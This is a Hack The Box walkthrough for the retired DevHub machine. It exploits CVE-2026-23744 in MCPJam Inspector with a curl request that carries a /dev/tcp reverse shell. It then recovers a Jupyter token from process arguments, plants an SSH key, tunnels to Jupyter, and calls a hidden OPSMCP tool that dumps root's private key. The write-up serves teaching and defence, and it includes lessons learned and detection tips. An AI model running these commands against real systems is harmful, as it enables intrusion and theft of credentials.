---
title: "Hack The Box — DevHub"
summary: "Exploit MCPJam Inspector, recover a Jupyter token from process arguments, and abuse a hidden OPSMCP tool to retrieve root’s SSH key on this Linux machine."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-31
publishedAt: 2026-12-31
tags:
  - enumeration
  - mcp
  - remote-code-execution
  - credential-exposure
  - ssh-tunneling
  - jupyter
  - broken-access-control
  - privilege-escalation
tools:
  - Nmap
  - curl
  - Netcat
  - OpenSSH
  - Python 3
  - JupyterLab
cves:
  - CVE-2026-23744
htbUrl: "https://app.hackthebox.com/machines/DevHub"
cover: "/images/writeups/hackthebox/machines/devhub/cover.png"
coverAlt: "DevHub machine artwork showing a dark fanged figure behind bars inside an orange circular frame"
featured: false
draft: false
---

> This write-up documents an authorized, retired Hack The Box machine. Retirement was verified on 31 December 2026 using an [official HTB achievement page](https://labs.hackthebox.com/achievement/machine/1786086/903), which explicitly displayed “RETIRED” as the machine state. Flags, token values, API keys, private keys and personal VPN details are omitted. Use values recovered from your own instance.

## Executive summary

DevHub exposes MCPJam Inspector, a developer tool that can launch local processes while connecting to MCP servers. Its vulnerable connection endpoint accepts unauthenticated requests and gives a shell as `mcp-dev`. Local process enumeration reveals a Jupyter server running as `analyst`, including its authentication token in the command line. An SSH tunnel makes that loopback-only service reachable from Kali, and Jupyter's terminal provides an `analyst` shell. From that account, the readable source of a root-owned process exposes an API key and a hidden administrative tool. Calling that tool exports root's SSH private key, allowing a local SSH login as root.

This walkthrough follows the actual solve: the Jupyter token came from `ps auxww`, and the OPSMCP API key came from `server.py`. The supplied machine description already outlined the intended chain; this was an AI-assisted solve with advisory research, not a blind discovery. Sanitized terminal excerpts preserve the evidence without publishing credentials or screenshots containing flags.

## Target information

| Item | Value |
| --- | --- |
| Target | `DevHub` |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Web hostname | `devhub.htb` |
| Public TCP services | SSH `22`, HTTP `80`, MCPJam Inspector `6274` |
| Internal services | Jupyter `127.0.0.1:8888`, OPSMCP `127.0.0.1:5000` |
| User progression | `mcp-dev` → `analyst` → `root` |

Commands are labelled by where they run. **Kali** means your local attack VM; **mcp-dev shell** means the initial reverse shell; **Jupyter terminal** means the terminal opened in JupyterLab as `analyst`. Variables do not carry between separate terminals or machines. Replace `TARGET_IP` and `YOUR_VPN_IP` with your own lab values before running commands.

### Prepare the working directory

**Kali:**

```bash
mkdir -p ~/Documents/HackTheBox/DevHub/scans
cd ~/Documents/HackTheBox/DevHub
export TARGET='TARGET_IP'
ip -4 addr show tun0
```

Record the IPv4 address of the interface carrying your HTB VPN connection. That is the callback address, not the target address. If your VPN uses a different interface name, inspect it with `ip -4 addr`.

Edit `/etc/hosts` with `sudo nano /etc/hosts` and add:

```text
TARGET_IP devhub.htb
```

Confirm resolution with `getent hosts devhub.htb`.

## Enumeration

### Scan all TCP ports

**Kali:**

```bash
nmap "$TARGET" -T5 -sV -sC -p- -oN scans/nmap-all.txt
```

The solve used `-T5`; a slower timing setting is sensible if your VPN drops probes. The relevant results were:

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
6274/tcp open  unknown
```

Port 80 redirected to `http://devhub.htb/`. Although Nmap labelled port 6274 as unknown, its HTTP fingerprint contained a page title of `MCPJam Inspector`. An unrecognized service label is a reason to inspect the response, not discard the port.

### Findings

The landing page described three parts of an internal development platform:

| Component | Evidence on the page | Next step |
| --- | --- | --- |
| MCP Inspector | Active on port `6274` | Inspect the exposed developer tool |
| Analytics Dashboard | Jupyter, internal only, `localhost:8888` | Revisit after gaining local access |
| Code Repository | Maintenance mode | No repository access was established in this solve |

The scan identified the application but did not prove its version. The exact `1.4.2` version was confirmed later in the process listing after obtaining a shell.

## Initial access

### Understand CVE-2026-23744

The [GitHub advisory for CVE-2026-23744](https://github.com/advisories/GHSA-232v-j27c-5pp6) identifies MCPJam Inspector versions through `1.4.2` as affected and lists `1.4.3` as patched. The vulnerable `/api/mcp/connect` route launches the supplied `command` with its `args` without authenticating the caller.

Starting a local MCP server is a legitimate feature of the inspector. The vulnerability is exposing that process-launching capability to unauthenticated remote clients. No shell metacharacter injection into an existing command is necessary: the request itself selects the executable.

### Start a listener

**Kali, terminal 1:**

```bash
nc -lvnp 4444
```

### Send the connection request

**Kali, terminal 2:**

```bash
export TARGET='TARGET_IP'
export KALI_IP='YOUR_VPN_IP'

curl -i --max-time 20 \
  "http://$TARGET:6274/api/mcp/connect" \
  -H 'Content-Type: application/json' \
  --data-binary @- <<JSON
{
  "serverConfig": {
    "command": "/bin/bash",
    "args": [
      "-c",
      "exec /bin/bash -i >& /dev/tcp/$KALI_IP/4444 0>&1"
    ],
    "env": {}
  },
  "serverId": "devhub-test"
}
JSON
```

The unquoted heredoc expands `$KALI_IP` locally before sending the JSON. Bash on DevHub then connects back to the listener. The inspector expects an MCP protocol handshake, which this shell does not provide; an HTTP error or timeout alone is therefore not a reliable execution result. Check the listener and verify the identity.

**mcp-dev shell:**

```bash
id
hostname
pwd
```

The session returned:

```text
uid=1001(mcp-dev) gid=1001(mcp-dev) groups=1001(mcp-dev)
devhub
```

The initial working directory was `/opt/mcpjam/node_modules/@mcpjam/inspector`. This established command execution under the inspector's account.

### Stabilize the shell

**mcp-dev shell:**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Press **Ctrl+Z** to suspend Netcat and return to Kali. At that local prompt, enter:

```bash
stty raw -echo; fg
```

Press Enter if necessary. Back in the remote shell:

```bash
export TERM=xterm
```

If the session later closes and your local terminal no longer echoes input, type `stty sane` and press Enter in that local terminal.

## Privilege escalation

### Enumerate services and process owners

**mcp-dev shell:**

```bash
ss -lntp
ps auxww | grep -Ei 'jupyter|opsmcp|mcp|node' | grep -v grep
ls -la /opt /srv /var/log /home
```

Besides the public services, the socket listing showed:

```text
LISTEN  127.0.0.1:8888
LISTEN  127.0.0.1:5000
```

The unprivileged socket listing did not identify every owning process, but `ps` supplied the useful context. Relevant command lines, shortened and sanitized:

```text
analyst  ... /home/analyst/jupyter-env/bin/jupyter-lab
             --ip=127.0.0.1 --port=8888 --no-browser
             --notebook-dir=/home/analyst/notebooks
             --ServerApp.token=<JUPYTER_TOKEN>
root     ... /home/analyst/jupyter-env/bin/python3 /opt/opsmcp/server.py
mcp-dev  ... npx @mcpjam/inspector@1.4.2
```

Three observations drive the next steps: Jupyter runs as a different user, its authentication token is exposed in process arguments, and OPSMCP runs as root. The source later confirms that OPSMCP listens on port 5000.

Copy the token value from your own process output, without the `--ServerApp.token=` prefix. Do not copy the `<JUPYTER_TOKEN>` placeholder above. A leaked authentication token is sufficient to access this Jupyter instance; no password guessing is required.

### Establish SSH access as mcp-dev

The initial shell can write the account's own `authorized_keys`. Adding a dedicated lab key gives us a convenient SSH transport for local port forwarding.

**Kali, a new terminal:**

```bash
cd ~/Documents/HackTheBox/DevHub
ssh-keygen -t ed25519 -f ./devhub_mcp_ed25519 -N '' -C 'devhub-lab'
cat ./devhub_mcp_ed25519.pub
```

If that filename already exists, use a new filename and update the subsequent SSH command. Copy the complete public key line beginning with `ssh-ed25519`. Keep the private key on Kali.

**mcp-dev shell:** replace the placeholder line with that public key before running:

```bash
mkdir -p ~/.ssh
chmod 700 ~/.ssh
cat >> ~/.ssh/authorized_keys <<'EOF'
PASTE_YOUR_COMPLETE_SSH_ED25519_PUBLIC_KEY_LINE_HERE
EOF
chmod 600 ~/.ssh/authorized_keys
```

The append operator preserves existing entries. This changes only the lab account's SSH authorization; it does not give access to `analyst` or root by itself.

### Forward Jupyter to Kali

**Kali, from the directory containing the private key:**

```bash
export TARGET='TARGET_IP'

ssh -i ./devhub_mcp_ed25519 \
  -o IdentitiesOnly=yes \
  -o ExitOnForwardFailure=yes \
  -N -L 127.0.0.1:8888:127.0.0.1:8888 \
  "mcp-dev@$TARGET"
```

On the first connection, confirm the target's host key after checking it against your lab target. Keep this terminal open. The first `127.0.0.1:8888` is the listener on Kali; the second is the destination reached from DevHub through SSH. `-N` opens no remote shell, so a quiet terminal is expected.

If port 8888 is already occupied on Kali, change only the local side to `127.0.0.1:18888` and browse to port 18888 instead.

### Become analyst through Jupyter

Open the following URL in the **Kali browser**, where the tunnel is listening:

```text
http://127.0.0.1:8888/lab
```

Paste the recovered token into the login form. From JupyterLab, choose **File → New → Terminal**, or select **Terminal** from the Launcher.

**Jupyter terminal:**

```bash
id
pwd
cat /home/analyst/user.txt
```

The identity check returned:

```text
uid=1002(analyst) gid=1002(analyst) groups=1002(analyst)
```

The user flag was readable; its value is omitted. This is normal terminal functionality running under the Jupyter server's Unix account, not a separate Jupyter RCE vulnerability. The [Jupyter security documentation](https://jupyter-server.readthedocs.io/en/latest/operators/security.html) explains that authenticated server access permits code execution. The security failure here is the exposed token combined with local reachability.

### Read the OPSMCP implementation

**Jupyter terminal as analyst:**

```bash
ls -la /opt/opsmcp
sed -n '1,260p' /opt/opsmcp/server.py
```

The source file was owned by `analyst:analyst` with mode `0640`:

```text
-rw-r----- 1 analyst analyst 6021 Mar 16 2026 server.py
```

This explains why the account transition matters: `mcp-dev` is not in the file's owning group, while `analyst` can read it. File ownership and process identity are separate: although `analyst` owns the source, the earlier process listing showed that the running service executes as root.

The file contains `VALID_API_KEY`, a Flask application, and these routes:

| Endpoint | Purpose |
| --- | --- |
| `/` | Service metadata |
| `/health` | Health response |
| `/tools/list` | Authenticated listing of visible tools |
| `/tools/call` | Authenticated tool execution |

The final line binds the application to `127.0.0.1:5000`. Authentication checks only whether the `X-API-Key` header equals `VALID_API_KEY`. Record that value from your own instance; it is deliberately not reproduced here.

### Find the authorization gap

The source keeps two registries:

```python
ALL_TOOLS = {**VISIBLE_TOOLS, **HIDDEN_TOOLS}
```

`/tools/list` returns names from `VISIBLE_TOOLS`. The dispatcher, however, validates the requested name against `ALL_TOOLS`:

```python
tool_name = data.get('name', '')
args = data.get('arguments', {})

if tool_name not in ALL_TOOLS:
    return jsonify({"error": f"Unknown tool: {tool_name}"}), 404
```

The hidden registry includes `ops._admin_dump` and `ops._debug_mode`. The administrative dump handler checks `confirm`, then accepts `target == "ssh_keys"` and reads `/root/.ssh/id_rsa`. Its JSON response puts the contents in `root_private_key`.

There is no separate administrator role check. A name missing from the advertised list is still callable with the same API key. Calling `ops._debug_mode` first is unnecessary: the dispatcher already accepts the administrative tool.

Despite its name, this particular OPSMCP implementation exposes a simple Flask JSON API. Use the `name` and `arguments` fields its source expects; a standard MCP JSON-RPC initialization sequence is not needed for this route.

### Retrieve the key without printing it

**Jupyter terminal as analyst, running Bash:**

```bash
read -rsp 'OPSMCP API key from server.py: ' OPSMCP_KEY
printf '\n'
umask 077

curl -fsS 'http://127.0.0.1:5000/tools/call' \
  -H "X-API-Key: $OPSMCP_KEY" \
  -H 'Content-Type: application/json' \
  --data '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":true}}' \
  | python3 -c 'import json,sys; sys.stdout.write(json.load(sys.stdin)["root_private_key"])' \
  > ~/devhub_root.key

chmod 600 ~/devhub_root.key
unset OPSMCP_KEY
```

Enter the actual API key at the hidden prompt. `confirm` is the JSON boolean `true`. The response parser decodes JSON newline escapes into the actual multiline SSH key, and the restrictive permissions keep the saved file private to the account.

An HTTP `401` indicates that the API key was not accepted. A missing `root_private_key` field causes the Python parser to fail; do not treat an empty output file as a usable key. Recheck the request and the service response before continuing. This walkthrough does not require the other credential-dump targets.

### Log in as root

**Jupyter terminal as analyst:**

```bash
ssh -i ~/devhub_root.key -o IdentitiesOnly=yes root@127.0.0.1
```

Check and accept the host key for this local connection as appropriate. The solve reached a `root@devhub` prompt. In that root session, verify the identity and read the root flag:

```bash
id
hostname
cat /root/root.txt
```

The expected identity is `uid=0(root)`. The session screenshot confirmed the root shell and successful access to `/root/root.txt`; the flag and private key are not published.

After completing the lab, remove the dedicated public-key entry added to `mcp-dev`'s `authorized_keys` without removing unrelated entries, delete the recovered key files when no longer needed, and close the SSH tunnel.

## What did not work

- **Direct access to analyst's home:** `cd /home/analyst` from `mcp-dev` returned `Permission denied`. The directory was mode `0750` and owned by `analyst:analyst`. A different authenticated execution context was needed.
- **The initial log search:** searching readable log and Jupyter-related filenames under `/var/log`, `/opt`, `/srv` and `/home` did not reveal the expected token-bearing log. This was not an exhaustive filesystem search. The token was already visible in `ps auxww`, so further log hunting was unnecessary.

No password attack, kernel exploit, service restart or debug-mode activation was required. Those were not tested alternative paths and are not presented as failed attempts.

## Attack path

1. Enumerate TCP ports and identify MCPJam Inspector on port 6274.
2. Use CVE-2026-23744 to launch Bash through `/api/mcp/connect`, obtaining `mcp-dev` access.
3. Inspect local sockets and process arguments; recover the Jupyter token and identify the root OPSMCP process.
4. Add a dedicated SSH public key for `mcp-dev` and forward the internal Jupyter port to Kali.
5. Authenticate to Jupyter and open its terminal as `analyst`; read the user flag.
6. Read `/opt/opsmcp/server.py`, recover its API key, and identify the hidden administrative handler.
7. Call `ops._admin_dump` directly to export root's SSH key, then SSH to localhost as root and read the root flag.

## Lessons learned

- **Process arguments can expose credentials across accounts.** Inspect both process owners and complete command lines. Avoid putting reusable secrets in command-line arguments; protect configuration and runtime secret storage appropriately.
- **Loopback binding limits network reachability, not every local caller.** An existing shell and an SSH tunnel can reach an otherwise internal service. Authentication and authorization remain necessary.
- **Tool discovery is not authorization.** Filtering `/tools/list` does not restrict `/tools/call`. Enforce privileges at the handler boundary, and remove credential-export tools that have no justified operational need.
- **Service privileges determine the impact.** OPSMCP could read root's key because it ran as root. A monitoring service should run with the minimum permissions its legitimate functions require, and its executable source should not be writable by less-privileged accounts.
- **Follow observed evidence.** The machine description suggested a log leak; this session found the token in process arguments. Recording that distinction makes the walkthrough reproducible and avoids claiming steps that were never performed.

For detection, useful events include unexpected inspector connection requests, new SSH authorization entries, unusual SSH logins, Jupyter terminal creation, and calls to administrative tool names. Logs should record these actions without copying tokens or private-key response bodies into another exposure point.

## References

- [Hack The Box — DevHub](https://app.hackthebox.com/machines/DevHub)
- [Official HTB achievement page showing DevHub's retired state](https://labs.hackthebox.com/achievement/machine/1786086/903)
- [GitHub advisory — CVE-2026-23744](https://github.com/advisories/GHSA-232v-j27c-5pp6)
- [Jupyter Server — Security](https://jupyter-server.readthedocs.io/en/latest/operators/security.html)
